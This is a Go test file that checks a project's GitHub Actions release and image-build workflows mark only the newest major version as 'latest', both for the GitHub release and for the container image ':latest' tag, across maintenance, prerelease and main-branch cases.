// TestTheTagReleaseEditsTheReleaseWithTheLatestDecision runs release.yml's
// own latest step over the tree its checkout picks, in an origin carrying
// v8.0.0 and a tag whose own tree edited the predicate to answer true, and
// pins softprops to its output: the edit says make_latest explicitly — an
// edit that omits it takes GitHub's default — and appends GitHub's generated
// notes only to the latest release. The answer is main's predicate's, the
// copy version.yml asked when it created the release.
//
// Mutations seen red:
//   - make_latest dropped from the softprops step: "softprops reads the
//     decision" fails;
//   - `ref: main` dropped from the release job's checkout: "a v7
//     maintenance tag below v8" answers the tag tree's true.
func TestTheTagReleaseEditsTheReleaseWithTheLatestDecision(t *testing.T) {
	steps := jobSteps(t, tagReleaseWorkflowPath, "release")
	lineAt := stepByID(t, steps, "line", tagReleaseWorkflowPath)
	softprops := -1
	for i, st := range steps {
		if strings.HasPrefix(st.Uses, "softprops/action-gh-release@") {
			softprops = i
		}
	}
	t.Run("softprops reads the decision", func(t *testing.T) {
		if softprops < 0 {
			t.Fatalf("%s's release job has no softprops step", tagReleaseWorkflowPath)
		}
		if lineAt > softprops {
			t.Errorf("the latest step runs at %d, after softprops at %d", lineAt, softprops)
		}
		with := steps[softprops].With
		if with["make_latest"] != "${{ steps.line.outputs.latest }}" {
			t.Errorf("softprops' make_latest is %q, want the line step's output — an edit without it takes GitHub's default and can promote a maintenance release", with["make_latest"])
		}
		if with["generate_release_notes"] != "${{ steps.line.outputs.latest == 'true' }}" {
			t.Errorf("softprops' generate_release_notes is %q — a maintenance release must not get notes GitHub computes against the newest major", with["generate_release_notes"])
		}
	})
	if steps[lineAt].Env["TAG"] != "${{ github.ref_name }}" || strings.Contains(steps[lineAt].Run, "${{") {
		t.Errorf("the latest step must read the tag through env TAG=${{ github.ref_name }}, with no expression in its run")
	}
	checkout := stepCheckout(t, steps, lineAt, tagReleaseWorkflowPath)
	for _, tc := range []struct {
		name, tag  string
		wantLatest string
	}{
		{name: "a v7 maintenance tag below v8", tag: "v7.43.2", wantLatest: "false"},
		{name: "a v8 tag", tag: "v8.0.1", wantLatest: "true"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			work := tagCheckout(t, checkout.With["ref"], tc.tag, "v7.43.1", "v8.0.0")
			r := runStepText(t, steps[lineAt].Run, work, map[string]string{"TAG": tc.tag})
			if r.code != 0 {
				t.Fatalf("exit %d\nlog: %s", r.code, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest || strings.Contains(r.log, "TAG TREE LATEST") {
				t.Errorf("latest=%q, want %q from main's predicate\nlog: %s", got, tc.wantLatest, r.log)
			}
		})
	}
}

// TestTheImageMovesLatestOnlyFromTheNewestMajor runs _build-image.yml's own
// latest step over the tree its checkout picks — main's predicate, in an
// origin whose tag edited its own to answer true — and pins
// metadata-action's flavor to it: its default (latest=auto) tags every v*
// tag `:latest`, a v7 hotfix after v8 included.
//
// Mutations seen red:
//   - the flavor input dropped from "Compute tags": "the index tags read the
//     decision" fails;
//   - `ref: main` dropped from the predicate's checkout: "a v7 maintenance
//     tag below v8 leaves :latest" answers the tag tree's true.
func TestTheImageMovesLatestOnlyFromTheNewestMajor(t *testing.T) {
	steps := jobSteps(t, buildImageWorkflowPath, "merge")
	lineAt := stepByID(t, steps, "line", buildImageWorkflowPath)
	metaAt := stepByID(t, steps, "meta", buildImageWorkflowPath)
	t.Run("the index tags read the decision", func(t *testing.T) {
		if lineAt > metaAt {
			t.Errorf("the latest step runs at %d, after the tags are computed at %d", lineAt, metaAt)
		}
		if got := strings.TrimSpace(steps[metaAt].With["flavor"]); got != "latest=${{ steps.line.outputs.latest }}" {
			t.Errorf("metadata-action's flavor is %q, want latest=${{ steps.line.outputs.latest }} — the default latest=auto tags every v* tag :latest", got)
		}
	})
	checkout := stepCheckout(t, steps, lineAt, buildImageWorkflowPath)
	if checkout.If != "${{ startsWith(github.ref, 'refs/tags/v') }}" || checkout.With["sparse-checkout"] != "scripts/ci" {
		t.Errorf("the merge job's checkout is `if: %s`, sparse %q — a tag build needs scripts/ci only", checkout.If, checkout.With["sparse-checkout"])
	}
	if strings.Contains(steps[lineAt].Run, "${{") {
		t.Errorf("the latest step embeds a GitHub expression in its run — pass event values through env")
	}
	for _, tc := range []struct {
		name, ref, refName string
		wantLatest         string
	}{
		{name: "a v7 maintenance tag below v8 leaves :latest", ref: "refs/tags/v7.43.2", refName: "v7.43.2", wantLatest: "false"},
		{name: "a v8 tag moves :latest", ref: "refs/tags/v8.0.1", refName: "v8.0.1", wantLatest: "true"},
		{name: "a prerelease tag leaves :latest", ref: "refs/tags/v9.0.0-rc.1", refName: "v9.0.0-rc.1", wantLatest: "false"},
		{name: "a main build never moves :latest", ref: "refs/heads/main", refName: "main", wantLatest: "false"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tag := ""
			if strings.HasPrefix(tc.ref, "refs/tags/") {
				tag = tc.refName
			}
			work := tagCheckout(t, checkout.With["ref"], tag, "v7.43.1", "v8.0.0")
			r := runStepText(t, steps[lineAt].Run, work, map[string]string{"REF": tc.ref, "REF_NAME": tc.refName})
			if r.code != 0 {
				t.Fatalf("exit %d\nlog: %s", r.code, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest || strings.Contains(r.log, "TAG TREE LATEST") {
				t.Errorf("latest=%q, want %q from main's predicate\nlog: %s", got, tc.wantLatest, r.log)
			}
		})
	}
}
